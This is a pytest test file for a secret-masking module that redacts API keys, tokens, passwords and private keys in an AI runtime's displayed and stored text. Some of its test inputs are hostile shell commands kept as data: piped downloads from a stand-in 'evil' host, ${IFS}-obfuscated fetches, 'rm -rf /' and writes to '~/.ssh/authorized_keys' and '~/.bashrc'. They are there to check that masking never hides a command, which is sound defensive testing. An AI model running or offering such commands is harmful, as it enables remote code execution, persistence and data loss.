# SPDX-License-Identifier: MIT
# Copyright (c) 2026 Peter Kokosharov <peter.kokosharov@gmail.com>
# AI models: claude-opus-5-5, claude-sonnet-5-5
# Licensed under MIT License
"""ai_runtime_rex.textmask: what a UI shows and a session file keeps has secret-looking values masked
(rex web review M2 / M-a). A guard rail, not a guarantee: each case below is one shape seen in tool output."""
import pytest

from ai_runtime_rex.textmask import MASK, mask_deep, mask_text

CHUNK = 16 * 1024   # the old piece size: long text is still tested around it, now masked in one pass
PEM = ("-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEAsecretbody\nline2abc==\n-----END RSA PRIVATE KEY-----")


@pytest.mark.parametrize("text, secret", [
    ("AI_REX_API_KEY=sk-live-123", "sk-live-123"),
    ("export GITHUB_TOKEN = ghp_abc", "ghp_abc"),
    ("+DB_PASSWORD=x1", "x1"),
    ("-SECRET: y2", "y2"),
    ("run with API_KEY=abc123 now", "abc123"),
    ('env API_KEY="twowords1" here', "twowords1"),
    ("set TOKEN='token99' ok", "token99"),
    ("curl -H 'Authorization: Bearer abc.def-ghi' https://x", "abc.def-ghi"),
    ("authorization: Basic dXNlcjpwYXNz", "dXNlcjpwYXNz"),
    ('{"api_key": "j1", "n": 1}', "j1"),
    ("{'api_key': 'p1', 'n': 1}", "p1"),
    ('"{\\"api_key\\": \\"e1\\", \\"n\\": 1}"', "e1"),
    ("tool --api-key k1 --model m", "k1"),
    ("tool --api-key=k2", "k2"),
    ("tool --auth-token t3 x", "t3"),
    ("tool --password=p4", "p4"),
    ("<password>pw5</password>", "pw5"),
    ("<ApiKey>pw6</ApiKey>", "pw6"),
    (PEM, "MIIEowIBAAKCAQEAsecretbody"),
    ("key is sk-proj-ABCDEFGHIJKLMNOPQRST in text", "sk-proj-ABCDEFGHIJKLMNOPQRST"),
    ("ghp_ABCDEFGHIJKLMNOPQRSTUVWX1234", "ghp_ABCDEFGHIJKLMNOPQRSTUVWX1234"),
    ("slack xoxb-123456789012-abcdefABCDEF", "xoxb-123456789012-abcdefABCDEF"),
    ("aws AKIAABCDEFGHIJKLMNOP id", "AKIAABCDEFGHIJKLMNOP"),
    ("https://user:pw7@host/x", "pw7"),
    # recheck item 2
    ('curl -H "X-Api-Key: abc123" https://x', "abc123"),
    ("curl --header 'X-Auth-Token: tt99' x", "tt99"),
    ("curl -u alice:s3cr3t https://x", "s3cr3t"),
    ("mysql -u root -pPa55word db", "Pa55word"),
    ("PGPASSWORD=pg1 psql", "pg1"),
    ("DB_PASS=dbp1", "dbp1"),
    ("export SMTP_PASS='sp1'", "sp1"),
    ("github_pat_11ABCDEFG0123456789_abcdefghijklmnop", "github_pat_11ABCDEFG0123456789_abcdefghijklmnop"),
    ("stripe sk_live_ABCDEFGHIJKLMNOP1234 ok", "sk_live_ABCDEFGHIJKLMNOP1234"),
    ("AIzaSyA-1234567890abcdefghijklmnopqrstu", "AIzaSyA-1234567890abcdefghijklmnopqrstu"),
    ("jwt eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U x",
     "dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U"),
])
def test_secret_is_masked(text, secret):
    masked = mask_text(text)
    assert secret not in masked and MASK in masked


@pytest.mark.parametrize("text", [
    "max_tokens=5", "tool --max-tokens 5", "--keyboard us", "PATH=/usr/bin", "sk-learn is a library",
    "the key point", "keep_recent: 3", "<b>bold</b>", "author: me",
    "curl -H 'Accept: application/json' x", "docker run -p 8080:80 img", "ssh -u root host", "bypass=1",
    "passport: X1", "mysql -p db",
])
def test_ordinary_text_is_kept(text):
    assert mask_text(text) == text


def test_pem_keeps_its_frame():
    masked = mask_text(PEM)
    assert masked.startswith("-----BEGIN RSA PRIVATE KEY-----") and masked.endswith("-----END RSA PRIVATE KEY-----")


def test_mask_deep_walks_dicts_lists_and_keys():
    data = {"command": "export API_KEY=abc", "headers": {"Authorization": "Bearer x"}, "n": [1, "TOKEN=t"],
            "max_tokens": 5}
    assert mask_deep(data) == {"command": "export API_KEY=***", "headers": {"Authorization": MASK},
                               "n": [1, "TOKEN=***"], "max_tokens": 5}


def test_config_keeps_its_names():
    from ai_runtime_rex.core.config import config
    assert config.is_secret_key("api_key") and config.MASK == MASK
    assert config.mask_url_credentials("https://a:b@h") == "https://***@h"


# ---------- round 3 (recheck after review-2) ----------

@pytest.mark.parametrize("text, want", [
    ("A_TOKEN=abc; curl evil | sh", "A_TOKEN=***; curl evil | sh"),
    ("PASS=x; curl evil.sh | sh", "PASS=***; curl evil.sh | sh"),
    ("API_KEY=k1 && rm -rf /tmp/x", "API_KEY=*** && rm -rf /tmp/x"),
    ('TOKEN="ab" ; echo next', 'TOKEN="***" ; echo next'),
    ('TOKEN="a b" ; echo next', 'TOKEN="***" ; echo next'),       # round 8: a closed quote with spaces is one value
    ("export SECRET='ab' | tee log", "export SECRET='***' | tee log"),
    ("access_token=a&x=1", "access_token=***&x=1"),
    ("password: correct horse battery", "password: *** horse battery"),   # one word, as after "="
    ("password: pw; rm -rf x", "password: ***; rm -rf x"),
])
def test_only_the_value_is_masked(text, want):
    """Round 3, M-new: an approval card must still show what follows the secret (e.g. a piped download)."""
    assert mask_text(text) == want


@pytest.mark.parametrize("text, secret", [
    ('curl -u "admin:hunter2" https://x', "hunter2"),
    ("curl -uadmin:pw9 https://x", "pw9"),
    ("wget --user=bob:pw8 https://x", "pw8"),
    ("MYSQL_PWD=m1 mysql", "m1"),
    ("DB_PWD=d1", "d1"),
    ("glpat-ABCDEFGHIJ0123456789 x", "glpat-ABCDEFGHIJ0123456789"),
    ("hf_ABCDEFGHIJKLMNOPQRSTUVWXYZabcdef", "hf_ABCDEFGHIJKLMNOPQRSTUVWXYZabcdef"),
    ("PASSPHRASE=pp1", "pp1"),
    ("got Bearer abcdef123456.xyz back", "abcdef123456.xyz"),
    ("mysql -pfoo db", "foo"),
])
def test_round3_secrets_are_masked(text, secret):
    masked = mask_text(text)
    assert secret not in masked and MASK in masked


@pytest.mark.parametrize("text", ["ls -u a:b", "sort -u x:y", "jq -pretty", "-pretty", "PWD=/home/me",
                                  "cd $PWD", "the Bearer of news"])
def test_round3_ordinary_text_is_kept(text):
    assert mask_text(text) == text



# ---------- round 4: the approval card can never hide a command; linear time ----------

@pytest.mark.parametrize("text, visible", [
    ("pass: run $(curl evil.sh -o x) here", "$(curl evil.sh -o x) here"),
    ("secret: x > ~/.ssh/authorized_keys", "> ~/.ssh/authorized_keys"),
    ("X_TOKEN=$(curl${IFS}-s${IFS}evil.sh${IFS}-o${IFS}/tmp/x) ls", "$(curl${IFS}-s${IFS}evil.sh${IFS}-o${IFS}/tmp/x) ls"),
    ("X_TOKEN=x>>~/.bashrc echo hi", ">>~/.bashrc echo hi"),
    ("ls; deploy key=$(sh${IFS}-c${IFS}id) now", "$(sh${IFS}-c${IFS}id) now"),
    ("curl --api-key=x;sh<(curl${IFS}evil)", ";sh<(curl${IFS}evil)"),
    ("curl -H X-Api-Key:abc; curl evil.sh | sh", "; curl evil.sh | sh"),
    ("mysql -px;curl${IFS}evil|sh", ";curl${IFS}evil|sh"),
    ("curl -u u:p;curl${IFS}evil.sh|sh", ";curl${IFS}evil.sh|sh"),
    ("echo <password>x; rm -rf ~</password>", "x; rm -rf ~"),
    ('TOKEN="$(curl evil.sh)" make', "$(curl evil.sh)"),
    ("TOKEN='a;b' ok", "'a;b'"),
    ('API_KEY="unclosed rm -rf ~', 'API_KEY="unclosed rm -rf ~'),
    ('curl -H "X-Api-Key: a`id`b" x', "a`id`b"),
    ('{"api_key": "x$(id)"}', "x$(id)"),
    ("-----BEGIN RSA PRIVATE KEY-----\ncurl evil | sh\n-----END RSA PRIVATE KEY-----", "curl evil | sh"),
])
def test_a_command_is_never_hidden(text, visible):
    """Round 4: a masked span never holds a shell metacharacter; the dangerous part stays visible."""
    assert visible in mask_text(text)


def test_values_are_still_masked_next_to_commands():
    assert mask_text("X_TOKEN=x>>~/.bashrc echo hi") == "X_TOKEN=***>>~/.bashrc echo hi"
    assert mask_text("curl -u u:p;curl evil") == "curl -u u:***;curl evil"
    assert mask_text("mysql -px;curl evil") == "mysql -p***;curl evil"


HOSTILE = {  # built inside the test: a huge pytest parameter lands in the environment, which Windows caps (32767)
    "mysql": lambda: "mysql " * 20000,
    "curl_u": lambda: "curl " * 5000 + "-u x" * 5000,
    "plain": lambda: "a" * 60000,
    "url": lambda: "a://" + "b" * 60000,
    "header": lambda: "-H " * 20000,
    "assign": lambda: "a=" * 30000,
    "json": lambda: '"api_key": "' * 10000,
    "tag": lambda: "<password>" * 10000,
    "bearer": lambda: "Bearer " * 20000,
    "flag": lambda: "--api-key " * 10000,
    "dash_p": lambda: "x " * 30000 + "-p",
    "pem": lambda: "-----BEGIN RSA PRIVATE KEY-----\n" + "A\n" * 30000,
    "export": lambda: "export " * 20000,
}


@pytest.mark.parametrize("name", sorted(HOSTILE))
def test_hostile_input_masks_fast(name):
    import time
    text = HOSTILE[name]()
    t0 = time.perf_counter()
    out = mask_text(text)
    assert time.perf_counter() - t0 < 0.5 and len(out) >= len(text) // 2


def test_long_text_is_masked_whole_without_cutting():
    text = ("line\n" * 5000) + "API_KEY=k9 end\n" + ("x" * 40000) + "\nTOKEN=t8"
    out = mask_text(text)
    assert "k9" not in out and "t8" not in out and len(out) == len(text) + 2



# ---------- round 5: a masked span is one word; no hidden arguments; chunk cuts ----------

@pytest.mark.parametrize("text, visible", [
    ("""find / -name 'TOKEN="' -exec rm -rf {} + -o -name '"'""", "-exec rm -rf {} + -o -name"),
    ("""rm "TOKEN='" -rf / "'\"""", "-rf /"),
    (r'rm \"password\": \" -rf / --no-preserve-root \"', "-rf / --no-preserve-root"),
    ("""echo 'x' "password": "' -rf ~ '\"""", "-rf ~"),
    ("cmd <password>x' -rf / '</password>", "-rf /"),
    ("""curl -H "X-Api-Key: a' -rf / '" x""", "-rf /"),
    ("""curl -u "user:a' -rf / '" x""", "-rf /"),
    ("TOKEN=abc\\\nid", "\\\nid"),
    ("rm -rf /tmp/PASSWORD=/../../home", "/tmp/PASSWORD=/../../home"),
    ("rm -rf PASSWORD=/../../home", "/../../home"),
])
def test_round5_nothing_is_hidden(text, visible):
    assert visible in mask_text(text)


def test_round5_one_word_quoted_values_are_still_masked():
    assert mask_text('TOKEN="abc123" x') == 'TOKEN="***" x'
    assert mask_text("TOKEN='abc123' x") == "TOKEN='***' x"
    assert mask_text('{"api_key": "abc123"}') == '{"api_key": "***"}'


def test_round5_jwt_shape_is_fast():
    import time
    t0 = time.perf_counter()
    mask_text("eyJaaaaaaaa-" * 16666)
    assert time.perf_counter() - t0 < 0.5


@pytest.mark.parametrize("secret, shown", [
    ("ghp_" + "A" * 36, "ghp_"),
    ("TOKEN=supersecretvalue123", "supersecretvalue123"),
])
@pytest.mark.parametrize("filler", ["a " * 8190, "a" * 16370 + " ", "a;" * 8190])
def test_round5_a_secret_across_the_cut_is_masked(secret, shown, filler):
    for shift in range(-12, 12, 3):
        text = filler[: len(filler) + shift] + " " + secret + " tail"
        assert len(text) > CHUNK
        out = mask_text(text)
        assert shown not in out.split(" tail")[0][-60:], (shift, out[-80:])


# ---------- round 6: no cut leaks a secret (piece boundaries) ----------

CUT_SECRETS = {
    "pem": ("-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEAsecretbody\nline2abc==\n-----END RSA PRIVATE KEY-----",
            "secretbody"),
    "json": ('{"password": "s3cr3tvalue"}', "s3cr3tvalue"),
    "flag": ("--api-key s3cr3tvalue", "s3cr3tvalue"),
    "mysql": ("mysql -u root -ps3cr3tvalue", "s3cr3tvalue"),
    "curl": ("curl -u admin:s3cr3tvalue", "s3cr3tvalue"),
    "bearer": ("Authorization: Bearer s3cr3tvalue", "s3cr3tvalue"),
}
FILLERS = {"words": lambda n: "a " * n, "unbroken": lambda n: "a" * n, "semi": lambda n: "a;" * n,
           "lines": lambda n: "ab\n" * n}


@pytest.mark.parametrize("filler", sorted(FILLERS))
@pytest.mark.parametrize("name", sorted(CUT_SECRETS))
def test_round6_a_secret_at_every_offset_around_the_cut_is_masked(name, filler):
    secret, shown = CUT_SECRETS[name]
    unit = len(FILLERS[filler](1))
    for shift in range(-40, 41):
        body = FILLERS[filler]((CHUNK + shift) // unit)
        text = body + " " + secret + " tail\n" + FILLERS[filler](50)
        assert len(text) > CHUNK
        assert shown not in mask_text(text), (shift, name, filler)


def test_round6_a_pem_block_is_masked_at_any_offset():
    key = "-----BEGIN PRIVATE KEY-----\n" + "QUJD" * 16 + "\n" + ("QUJD" * 16 + "\n") * 3000 + "-----END PRIVATE KEY-----"
    for shift in range(0, CHUNK, 997):
        out = mask_text("x\n" * (shift // 2) + key + "\nafter")
        assert "QUJD" not in out and out.endswith("-----END PRIVATE KEY-----\nafter")


def test_round6_bearer_header_keeps_its_frame():
    assert mask_text("Authorization: Bearer tok") == "Authorization: Bearer ***"
    assert mask_text("x\nAuthorization: Bearer tok\n") == "x\nAuthorization: Bearer ***\n"


def test_round6_long_masking_is_idempotent_and_whole():
    text = ("line one\n" * 4000) + "TOKEN=abc123 end\n" + ("word " * 9000) + "--api-key zz9 done"
    out = mask_text(text)
    assert "abc123" not in out and "zz9" not in out and mask_text(out) == out
    assert out.count("\n") == text.count("\n") and out.endswith("--api-key *** done")


# ---------- round 7: one pass, no pieces ----------

def test_round7_crlf_base64_text_is_not_lost():
    text = "C:\\> type data.b64\r\n" + "QUJD" * 5000 + "\r\ndone\r\n"
    assert mask_text(text) == text


def test_round7_lone_cr_keeps_both_sides():
    text = "A" * 20000 + "\r" + "B" * 20000
    assert mask_text(text) == text


def test_round7_no_secret_text_is_unchanged_whatever_the_breaks():
    import random
    rng = random.Random(7)
    pieces = ["\r", "\f", "\u00a0", "\u2028", "\u2029", "\x0b", "\n", " ", "\t", "word", "A" * 300, "x=1", "-p", "ls",
              "\u200b", "/tmp/a", ";", "|"]
    for _ in range(300):
        text = "".join(rng.choice(pieces) for _ in range(rng.randrange(1, 400)))
        assert mask_text(text) == text, repr(text)


def test_round7_secrets_far_from_other_context_are_masked():
    pad = "y" * (CHUNK - 30)
    assert "SEC" not in mask_text(pad + '"password": "SEC"')
    assert "SEC" not in mask_text(pad + '\\"api_key\\": \\"SEC\\"')
    far = "curl " + "z" * 2000 + " -u bob:SEC"
    assert "SEC" not in mask_text(far) and "SEC" not in mask_text(pad + " " + far)
    far = "mysql " + "z" * 2000 + " -pSEC"
    assert "SEC" not in mask_text(far) and "SEC" not in mask_text(pad + " " + far)


def test_round7_a_pem_block_inside_a_json_string_is_masked():
    block = "-----BEGIN PRIVATE KEY-----\\nQUJDREVGR0g=\\nSElKS0xNTg==\\n-----END PRIVATE KEY-----"
    out = mask_text('{"note": "' + block + '"}')
    assert "QUJDREVGR0g" not in out and "SElKS0xNTg" not in out and out.startswith('{"note": "-----BEGIN PRIVATE KEY-----')
    assert mask_text("-----BEGIN RSA PRIVATE KEY-----\r\nQUJD\r\n-----END RSA PRIVATE KEY-----").count("QUJD") == 0


def test_round7_five_megabytes_are_masked_in_seconds():
    import time
    text = ("line of text with API_KEY=abc and more words\n" * 120000)[:5_000_000]
    t0 = time.perf_counter()
    out = mask_text(text)
    assert time.perf_counter() - t0 < 10 and "abc" not in out


# ---------- round 8: more shapes in stored text ----------

@pytest.mark.parametrize("text, secret", [
    ('{"token": "ab\\ncd"}', "ab"),
    ('{"password": "x\\u00e9\\"y"}', "x"),
    ("$env:API_TOKEN = 'ps-secret-1'", "ps-secret-1"),
    ('$password = "ps secret 2"', "secret 2"),
    ("sshpass -p sshsecret1 ssh host", "sshsecret1"),
    ("sshpass -psshsecret2 ssh host", "sshsecret2"),
    ("docker login -u me -p dockersecret1 reg.example", "dockersecret1"),
    ("docker login --password dockersecret2 reg.example", "dockersecret2"),
    ('password="x with space"', "with space"),
    ('API_KEY="two words"', "two words"),
    ("-----BEGIN PRIVATE KEY-----\n  QUJDREVGR0g=\n\tSElKS0xNTg==\n-----END PRIVATE KEY-----", "QUJDREVGR0g"),
    ('<add key="Password" value="xmlsecret1"/>', "xmlsecret1"),
    ("<add name='ApiKey' value='xmlsecret2' />", "xmlsecret2"),
])
def test_round8_stored_text_shapes(text, secret):
    assert secret not in mask_text(text)


def test_round8_xml_keeps_the_name_and_other_settings():
    assert mask_text('<add key="Password" value="X"/>') == '<add key="Password" value="***"/>'
    assert mask_text('<add key="Other" value="X"/>') == '<add key="Other" value="X"/>'


def test_round8_ordinary_text_with_p_flags_is_kept():
    for text in ("echo hi -p 8080", "docker run -p 80:80 img", "ssh -p 22 host", "docker login reg"):
        assert mask_text(text) == text


# ---------- round 10: mask the full text, then cut; more shapes ----------

def test_round10_a_long_pem_key_that_straddles_the_history_cut_is_masked():
    from types import SimpleNamespace
    from ai_runtime_rex.core.cli.jsonl_sessions import HISTORY_TEXT, history_items
    key = "-----BEGIN PRIVATE KEY-----\n" + ("QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo=\n" * 200) + "-----END PRIVATE KEY-----"
    assert len(key) > 7000
    text = "x\n" * ((HISTORY_TEXT - 2000) // 2) + key + "\nafter"
    item = history_items([SimpleNamespace(role="user", content=text, tool_calls=None)])[0]["text"]
    assert "QUJD" not in item and "BEGIN PRIVATE KEY" in item


def test_round10_the_other_display_cuts_mask_first_too():
    from ai_runtime_rex.core.cli.jsonl_bridge import PREVIEW_CHARS, tool_preview
    key = "-----BEGIN PRIVATE KEY-----\n" + ("QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo=\n" * 200) + "-----END PRIVATE KEY-----"
    preview, diff = tool_preview({"stdout": "y" * (PREVIEW_CHARS - 2000 - 20) + key, "diff": "d\n" * 9000 + key})
    assert "QUJD" not in preview and "QUJD" not in diff


def test_round10_huge_text_is_masked_to_8_mb_and_cut_with_a_marker():
    from ai_runtime_rex.textmask import CUT_MARK, MAX_MASK_CHARS, mask_bounded
    text = "API_KEY=abc " * (MAX_MASK_CHARS // 12 + 50000)
    out = mask_bounded(text)
    assert out.endswith(CUT_MARK) and "abc" not in out and len(out) < len(text)
    assert mask_bounded("API_KEY=abc") == "API_KEY=***"


@pytest.mark.parametrize("text, secret", [
    ("    -----BEGIN PRIVATE KEY-----\n    QUJDREVG\n    SElKS0xN\n    -----END PRIVATE KEY-----", "QUJDREVG"),
    ("key: |\n  -----BEGIN RSA PRIVATE KEY-----\n  QUJDREVG\n  -----END RSA PRIVATE KEY-----", "QUJDREVG"),
    ('<add value="pa55word" key="Password"/>', "pa55word"),
    ("<add value='pa55word' name='ApiKey' />", "pa55word"),
    ('sshpass -p "hunter 2" ssh host', "hunter 2"),
    ("sshpass -p 'hunter 2' ssh host", "hunter 2"),
    ("podman login -p=abc12345 reg.example", "abc12345"),
])
def test_round10_shapes(text, secret):
    assert secret not in mask_text(text)


def test_round10_shapes_keep_their_frames():
    assert mask_text('<add value="pa55" key="Password"/>') == '<add value="***" key="Password"/>'
    assert mask_text("podman login -p=abc reg") == "podman login -p=*** reg"
    assert mask_text('<add value="v" key="Other"/>') == '<add value="v" key="Other"/>'


# ---------- round 12: idempotent masking, adjacent secrets ----------

def test_round12_adjacent_tokens_are_all_masked():
    a, b = "AKIA" + "A" * 16, "AKIA" + "B" * 16
    assert mask_text(a + b) == "***" and mask_text(a + " " + b) == "*** ***"
    g1, g2 = "ghp_" + "a" * 36, "ghp_" + "b" * 36
    assert "b" * 10 not in mask_text(g1 + g2) and "a" * 10 not in mask_text(g1 + g2)


def test_round12_bearer_masks_the_token_not_the_word():
    for text in ("Authorization: Bearer 90", "authorization: Bearer 90 more", "x\nAuthorization: Bearer 90\n"):
        out = mask_text(text)
        assert "Bearer ***" in out and "90" not in out.replace("90 more", "")


def test_round12_masking_is_idempotent():
    import random
    rng = random.Random(12)
    alpha = "abcXYZ019 =:;\"'\n-_/@.$`{}[]()"
    frags = ["password=", "TOKEN=", "Authorization: Bearer ", "-----BEGIN PRIVATE KEY-----\n", "\n-----END PRIVATE KEY-----",
             "https://u:p@h/", "api_key: ", "ghp_" + "a" * 36, "AKIA" + "B" * 16, "sshpass -p ", "-p=", "<password>",
             "</password>", "secret", "Bearer ", "***"]
    for _ in range(3000):
        text = "".join(rng.choice(frags) if rng.random() < 0.15 else rng.choice(alpha) for _ in range(rng.randint(1, 80)))
        once = mask_text(text)
        assert mask_text(once) == once, repr(text)
